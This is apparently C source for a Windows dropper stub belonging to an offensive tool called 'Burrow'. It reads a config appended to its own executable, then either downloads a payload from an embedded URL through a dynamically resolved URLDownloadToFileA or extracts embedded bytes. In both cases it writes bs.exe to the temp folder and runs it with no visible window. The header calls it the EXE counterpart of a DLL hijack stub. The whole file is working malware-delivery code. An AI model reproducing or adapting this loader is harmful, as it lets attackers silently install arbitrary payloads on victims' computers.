/*
 * exe_main.c — Minimal Windows console EXE stub for Burrow payload delivery.
 *
 * This is the standalone EXE equivalent of the DLL hijack stub. It reads its
 * own file, scans the last 4KB for the BRWD config marker, and either
 * downloads or extracts+executes the embedded payload.
 *
 * Compiled with: x86_64-w64-mingw32-gcc -s -O2 -o burrow_template.exe exe_main.c -lurlmon -lkernel32
 *
 * Config format (appended to EXE): same as DLL stub:
 *   BRWD (4 bytes) + mode (1 byte) + payload
 *   mode 0x01: download — uint16_le URL length + URL string
 *   mode 0x02: embedded — uint32_le data length + raw bytes
 */

#include <windows.h>
#include <stdio.h>

#define CONFIG_MAGIC     "BRWD"
#define CONFIG_MAGIC_LEN 4
#define MODE_DOWNLOAD    0x01
#define MODE_EMBEDDED    0x02

static char gModulePath[MAX_PATH];
static char gConfigBuf[4096];
static int  gConfigLen;

static int FindConfig(void) {
    HANDLE hFile;
    DWORD bytesRead, readPos, i;
    LARGE_INTEGER liSize;

    hFile = CreateFileA(gModulePath, GENERIC_READ, FILE_SHARE_READ,
                        NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE)
        return -1;

    if (!GetFileSizeEx(hFile, &liSize)) {
        CloseHandle(hFile);
        return -1;
    }

    readPos = (DWORD)liSize.QuadPart - sizeof(gConfigBuf);
    if (readPos > (DWORD)liSize.QuadPart) readPos = 0;
    SetFilePointer(hFile, readPos, NULL, FILE_BEGIN);

    gConfigLen = 0;
    ReadFile(hFile, gConfigBuf, sizeof(gConfigBuf) - 1, &bytesRead, NULL);
    gConfigBuf[bytesRead] = '\0';
    CloseHandle(hFile);

    for (i = bytesRead - CONFIG_MAGIC_LEN; i > 0; i--) {
        if (gConfigBuf[i]   == 'B' && gConfigBuf[i+1] == 'R' &&
            gConfigBuf[i+2] == 'W' && gConfigBuf[i+3] == 'D') {
            return (int)i;
        }
    }
    return -1;
}

int main(void) {
    int cfgOff;
    unsigned char mode;
    unsigned short urlLen;
    unsigned int embLen;
    char url[640];
    char tmpPath[MAX_PATH];
    char cmdLine[1200];
    HANDLE hFile;
    DWORD written;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    HRESULT (WINAPI *pDownload)(LPUNKNOWN,LPCSTR,LPCSTR,DWORD,LPBINDSTATUSCALLBACK);

    GetModuleFileNameA(NULL, gModulePath, MAX_PATH);

    cfgOff = FindConfig();
    if (cfgOff < 0) return 1;

    mode = (unsigned char)gConfigBuf[cfgOff + CONFIG_MAGIC_LEN];

    if (mode == MODE_DOWNLOAD) {
        urlLen = *(unsigned short *)(gConfigBuf + cfgOff + CONFIG_MAGIC_LEN + 1);
        if (urlLen > sizeof(url) - 1) return 1;
        memcpy(url, gConfigBuf + cfgOff + CONFIG_MAGIC_LEN + 3, urlLen);
        url[urlLen] = '\0';

        HMODULE hUrlmon = LoadLibraryA("urlmon.dll");
        if (!hUrlmon) return 1;

        pDownload = (void *)GetProcAddress(hUrlmon, "URLDownloadToFileA");
        if (!pDownload) return 1;

        GetTempPathA(MAX_PATH, tmpPath);
        strcat(tmpPath, "bs.exe");

        if (pDownload(NULL, url, tmpPath, 0, NULL) != S_OK) return 1;

        snprintf(cmdLine, sizeof(cmdLine), "\"%s\"", tmpPath);
        ZeroMemory(&si, sizeof(si));
        si.cb = sizeof(si);
        si.dwFlags = STARTF_USESHOWWINDOW;
        si.wShowWindow = SW_HIDE;
        CreateProcessA(NULL, cmdLine, NULL, NULL, FALSE,
                        CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);

    } else if (mode == MODE_EMBEDDED) {
        embLen = *(unsigned int *)(gConfigBuf + cfgOff + CONFIG_MAGIC_LEN + 1);
        if (embLen > 8*1024*1024) return 1;

        GetTempPathA(MAX_PATH, tmpPath);
        strcat(tmpPath, "bs.exe");

        hFile = CreateFileA(tmpPath, GENERIC_WRITE, 0, NULL,
                            CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hFile == INVALID_HANDLE_VALUE) return 1;
        WriteFile(hFile, gConfigBuf + cfgOff + CONFIG_MAGIC_LEN + 5, embLen, &written, NULL);
        CloseHandle(hFile);

        snprintf(cmdLine, sizeof(cmdLine), "\"%s\"", tmpPath);
        ZeroMemory(&si, sizeof(si));
        si.cb = sizeof(si);
        si.dwFlags = STARTF_USESHOWWINDOW;
        si.wShowWindow = SW_HIDE;
        CreateProcessA(NULL, cmdLine, NULL, NULL, FALSE,
                        CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }

    return 0;
}